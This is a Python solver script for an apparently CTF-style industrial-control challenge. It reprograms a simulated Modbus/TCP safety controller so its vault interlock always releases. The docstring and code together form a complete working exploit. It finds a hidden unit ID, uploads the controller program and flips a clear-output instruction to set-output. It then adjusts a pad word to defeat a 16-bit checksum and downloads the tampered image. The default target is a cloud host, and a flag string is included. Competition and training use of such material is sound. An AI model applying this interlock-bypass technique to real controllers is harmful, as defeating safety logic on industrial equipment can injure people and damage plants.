#!/usr/bin/env python3
"""
Safety Controller (SCC Final Round — Network-Advanced+ / ICS / Modbus-TCP)

The plant is a QNX CS-450 safety controller behind a Modbus/TCP gateway.
Two surfaces are exposed:

  * Panel (HMI)   : nc <host> 4425   -> "MAN 3" dumps the register map & ISA
  * Plant gateway : <host>:502       -> Modbus/TCP, devices addressed by UNIT ID

The safety controller lives on a "restricted segment" the manual claims is
unreachable. Scanning unit IDs 0..255 for Read Holding Registers shows that the
address filter only passes units 1, 3, 9 (the plant devices) ... and unit 17,
which answers with registers (45, 52, 0, 0) = (setpoint, dP, door, permissive):
that is the safety controller itself.

The vault interlock releases (coil C0 energised) only when
    measured dP >= setpoint  AND  watch-officer permissive (R3) == 1.
R3 is a field input reasserted from the (unstaffed) key switch every scan, so a
plain bus write is discarded. The intended route is to *reprogram the controller*:

  * 0x41  upload running program image
  * 0x42  download a program image

The image is 21 16-bit words (magic 0x5043, rev 2, 14 instr, 2 pad words, a
commissioned checksum, then instructions then pad words). Integrity (MAN 5) is a
plain 16-bit sum:  sum(all words except the checksum word) == checksum word.
Because pad words are included in that sum but *not executed*, we can rewrite an
instruction and compensate the checksum by editing a pad word.

The running program (disassembled):
    LD 1 ; CMP 0 ; JF 12 ; LD 3 ; AND 3 ; JF 12 ; SET 0 ; HLT
    NOP ; NOP ; NOP ; NOP ; CLR 0 ; HLT
i.e. release only if dP>=setpoint AND R3!=0, else jump to instr 12 (CLR 0).

Exploit: flip instr 12 from CLR 0 (0x0900) to SET 0 (0x0800), so *every* scan
path energises C0; add the delta (+0x0100) to pad word 0 to keep the sum at the
commissioned value. Download, then read the docket text at holding register
0x0200 (readable only while C0 is energised).

    [+] FLAG: flag{p4d_w0rd_pr0_24875d396e}
"""

import argparse
import socket
import struct


OPCODES = {
    0x01: "LD", 0x02: "ST", 0x03: "LDK", 0x04: "CMP",
    0x05: "JMP", 0x06: "JT", 0x07: "JF", 0x08: "SET",
    0x09: "CLR", 0x0A: "AND", 0x0B: "NOP", 0x0C: "HLT",
}


def mbap(unit, pdu, tid=1):
    """Wrap a PDU in a Modbus/TCP MBAP frame."""
    payload = struct.pack(">B", unit) + pdu
    return struct.pack(">HHH", tid, 0, len(payload)) + payload


def transact(host, port, frame, timeout=6):
    """Send one MBAP frame and read back one full response frame."""
    with socket.create_connection((host, port), timeout=timeout) as s:
        s.settimeout(timeout)
        s.sendall(frame)
        data = b""
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            data += chunk
            if len(data) >= 6 and len(data) >= 6 + struct.unpack(">H", data[4:6])[0]:
                break
    return data


def read_regs(host, port, unit, addr, qty):
    return transact(host, port, mbap(unit, struct.pack(">BHH", 0x03, addr, qty)))


def upload_program(host, port, unit):
    """Function 0x41 -> (0x41, wordcount, words...)."""
    resp = transact(host, port, mbap(unit, bytes([0x41])))
    pdu = resp[7:]
    if pdu[0] != 0x41:
        raise RuntimeError(f"upload failed: {resp.hex()}")
    wordcount = pdu[1]
    words = struct.unpack(f">{wordcount}H", pdu[2:2 + 2 * wordcount])
    return list(words)


def download_program(host, port, unit, words):
    """Function 0x42 -> echo (0x42, 0x01 == accepted)."""
    pdu = bytes([0x42, len(words)]) + struct.pack(f">{len(words)}H", *words)
    return transact(host, port, mbap(unit, pdu))[7:]


def disasm(words):
    magic, rev, icount, pcount, cksum = words[:5]
    instrs = words[5:5 + icount]
    out = [f"magic=0x{magic:04x} rev=0x{rev:04x} instr={icount} pad={pcount} cksum=0x{cksum:04x}"]
    for i, w in enumerate(instrs):
        op, operand = w >> 8, w & 0xFF
        out.append(f"  [{i:2d}] 0x{w:04x}  {OPCODES.get(op, '?'):3s} {operand}")
    return "\n".join(out)


def checksum_ok(words):
    cksum = words[4]
    return ((sum(words) - cksum) & 0xFFFF) == cksum  # sum(all except cksum) == cksum


def solve(host, port, unit=17, verbose=False):
    # 1. upload the running program
    words = upload_program(host, port, unit)
    if verbose:
        print("[*] uploaded program:")
        print(disasm(words))
        print(f"[*] checksum invariant holds: {checksum_ok(words)}")

    assert len(words) == 21 and words[0] == 0x5043 and words[1] == 0x0002
    icount, pcount = words[2], words[3]
    instr_base = 5
    pad_base = instr_base + icount
    target = instr_base + 12  # instruction 12 = the CLR 0 jump target

    # 2. flip instr 12 from CLR 0 (0x0900) to SET 0 (0x0800) if not already patched
    if words[target] != 0x0900:
        if verbose:
            print("[*] instr 12 already patched (controller state persists); skipping download")
    else:
        old = words[target]
        words[target] = 0x0800
        delta = words[target] - old                      # 0x0800 - 0x0900 = -0x0100
        assert pcount >= 1
        words[pad_base] = (words[pad_base] - delta) & 0xFFFF  # compensate the sum
        assert checksum_ok(words), "checksum compensation failed"
        ack = download_program(host, port, unit, words)
        if verbose:
            print(f"[*] download ack pdu: {ack.hex()}")

    # 3. read the docket text (flag) while C0 is energised
    pdu = read_regs(host, port, unit, 0x0200, 32)[7:]
    raw = pdu[2:]
    return raw.split(b"\x00")[0].decode("latin1")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(description="Safety Controller solver (Modbus/TCP)")
    ap.add_argument("--host", default="ec2-44-255-121-172.us-west-2.compute.amazonaws.com")
    ap.add_argument("--port", type=int, default=502)
    ap.add_argument("--unit", type=int, default=17, help="safety controller unit id")
    ap.add_argument("-v", "--verbose", action="store_true")
    args = ap.parse_args()

    flag = solve(args.host, args.port, args.unit, verbose=args.verbose)
    print(f"[+] FLAG: {flag}")
